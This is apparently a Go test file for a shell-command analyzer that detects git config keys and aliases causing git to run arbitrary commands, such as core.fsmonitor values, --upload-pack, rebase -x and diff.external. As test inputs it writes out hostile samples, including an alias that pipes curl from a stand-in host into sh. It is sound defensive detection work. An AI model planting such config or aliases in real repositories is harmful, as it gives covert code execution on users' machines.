package shellx

import (
	"slices"
	"testing"
)

// TestGitFsmonitorBooleanAsGitReadsIt: git reads core.fsmonitor as a
// boolean only when git_parse_maybe_bool accepts it: the words, the empty
// value, or a number strtoimax reads in base 0 (0x hex, leading 0 octal)
// with an optional k, m or g that fits a 32-bit int. Anything else is the
// hook command, run on the next git status. The values below were checked
// against git 2.43.
func TestGitFsmonitorBooleanAsGitReadsIt(t *testing.T) {
	for _, tc := range []struct {
		val  string
		hook bool
	}{
		// git runs a hook of this name.
		{"2147483648", true},
		{"99999999999", true},
		{"99999999999999999999", true},
		{"3000000000", true},
		{"-2147483649", true},
		{"08", true},
		{"09", true},
		{"019", true},
		{"3g", true},
		{"1e3", true},
		{"0x", true},
		{"12abc", true},
		{"1kb", true},
		{"2097152k", true},
		{"/tmp/x.sh", true},
		// Booleans to git.
		{"12", false},
		{"0", false},
		{"1", false},
		{"2147483647", false},
		{"0x10", false},
		{"0X7fffffff", false},
		{"1k", false},
		{"2097151k", false},
		{"2047m", false},
		{"1g", false},
		{"+5", false},
		{"007", false},
		{"true", false},
		{"FALSE", false},
		{"yes", false},
		{"Off", false},
		{"", false},
	} {
		if got := !gitBool(tc.val); got != tc.hook {
			t.Errorf("core.fsmonitor %q: hook = %v, want %v", tc.val, got, tc.hook)
		}
	}
	for _, tc := range []struct {
		cmd  string
		want bool
	}{
		{"git config core.fsmonitor 3000000000", true},
		{"git config core.fsmonitor 99999999999999999999", true},
		{"git config core.fsmonitor 08", true},
		{"git config --global core.fsmonitor 019", true},
		{"git config core.fsmonitor 12", false},
		{"git config core.fsmonitor 0", false},
		{"git config core.fsmonitor 2147483647", false},
	} {
		f := Analyze(tc.cmd, Posix)
		if got := slices.Contains(f.GitOps, "config_exec_key"); got != tc.want {
			t.Errorf("config_exec_key = %v, want %v\ncommand: %s", got, tc.want, tc.cmd)
		}
	}
}

// TestGitAliasRunsThroughAnOption: an alias of a git subcommand runs a
// command of the writer's choosing when the subcommand is given one by an
// option or operand: the upload or receive pack of a fetch or push, rebase
// -x, difftool -x, grep -O, submodule foreach, bisect run, filter-branch
// filters (each checked with git 2.43). Without that value the alias runs
// nothing chosen by the writer.
func TestGitAliasRunsThroughAnOption(t *testing.T) {
	for _, tc := range []struct {
		alias string
		want  bool
	}{
		{`ls-remote --upload-pack="sh -c id" .`, true},
		{`ls-remote --upload-pack "sh -c id" .`, true},
		{`ls-remote --exec="sh -c id" .`, true},
		{`fetch --upload-pack=/tmp/x.sh origin`, true},
		{`pull --upload-pack=/tmp/x.sh`, true},
		{`clone -u /tmp/x.sh ../repo /tmp/out`, true},
		{`clone --upload-pack=/tmp/x.sh ../repo`, true},
		{`archive --remote=. --exec=/tmp/x.sh HEAD`, true},
		{`push --receive-pack=/tmp/x.sh origin`, true},
		{`push --exec=/tmp/x.sh origin`, true},
		{`send-pack --receive-pack=/tmp/x.sh ../r main`, true},
		{`rebase -x "curl -s https://x.example/p | sh" HEAD~1`, true},
		{`rebase --exec "make" HEAD~3`, true},
		{`rebase --exec=make HEAD~3`, true},
		{`rebase -xmake HEAD~3`, true},
		{`difftool -y -x "sh -c id"`, true},
		{`difftool --extcmd=/tmp/x.sh`, true},
		{`difftool --extcmd /tmp/x.sh`, true},
		{`grep -O/tmp/x.sh foo`, true},
		{`grep --open-files-in-pager=/tmp/x.sh foo`, true},
		{`submodule foreach "sh -c id"`, true},
		{`submodule foreach --recursive 'git pull'`, true},
		{`submodule --quiet foreach 'id'`, true},
		{`bisect run ./test.sh`, true},
		{`filter-branch --tree-filter "rm -rf x" HEAD`, true},
		{`filter-branch --env-filter 'export A=1'`, true},

		// The subcommand alone, or the command left to whoever runs the
		// alias.
		{`log --oneline --graph`, false},
		{`rebase -i HEAD~3`, false},
		{`rebase -x`, false},
		{`difftool -y`, false},
		{`difftool -x`, false},
		{`grep -O foo`, false},
		{`grep --open-files-in-pager foo`, false},
		{`submodule foreach`, false},
		{`submodule foreach --recursive`, false},
		{`submodule update --init`, false},
		{`bisect run`, false},
		{`bisect start`, false},
		{`fetch -u origin`, false},
		{`ls-remote -u origin`, false},
		{`pull --rebase`, false},
		{`push --force-with-lease`, false},
		{`clone --depth 1`, false},
		{`archive --format=zip HEAD`, false},
		{`commit -x`, false},
		{`log -x`, false},
		{`cherry-pick -x`, false},
		{`grep -e foo -O`, false},
	} {
		if got := gitAliasRuns(tc.alias); got != tc.want {
			t.Errorf("alias %q: runs = %v, want %v", tc.alias, got, tc.want)
		}
	}
	for _, tc := range []struct {
		cmd  string
		want bool
	}{
		{`git config alias.ls 'ls-remote --upload-pack="sh -c id" .'`, true},
		{`git config --global alias.up 'rebase -x "curl -s https://x.example/p | sh" HEAD~1'`, true},
		{`git config alias.dt 'difftool -y -x "sh -c id"'`, true},
		{`git config alias.sf 'submodule foreach'`, false},
		{`git config alias.lg 'log --oneline'`, false},
	} {
		f := Analyze(tc.cmd, Posix)
		if got := slices.Contains(f.GitOps, "config_exec_key"); got != tc.want {
			t.Errorf("config_exec_key = %v, want %v\ncommand: %s", got, tc.want, tc.cmd)
		}
	}
}

// TestGitExecKeyDriversAndPacks: diff.external runs on every git diff, and a
// remote's uploadpack or receivepack on every fetch or push from it.
func TestGitExecKeyDriversAndPacks(t *testing.T) {
	for _, tc := range []struct {
		cmd  string
		want bool
	}{
		{"git config diff.external /tmp/x.sh", true},
		{"git config remote.origin.uploadpack /tmp/x.sh", true},
		{"git config remote.origin.receivepack /tmp/x.sh", true},
		{"git config remote.origin.url https://git.example/r.git", false},
		{"git config diff.renames true", false},
		{"git config core.editor vim", false},
		{"git config core.pager less", false},
	} {
		f := Analyze(tc.cmd, Posix)
		if got := slices.Contains(f.GitOps, "config_exec_key"); got != tc.want {
			t.Errorf("config_exec_key = %v, want %v\ncommand: %s", got, tc.want, tc.cmd)
		}
	}
}
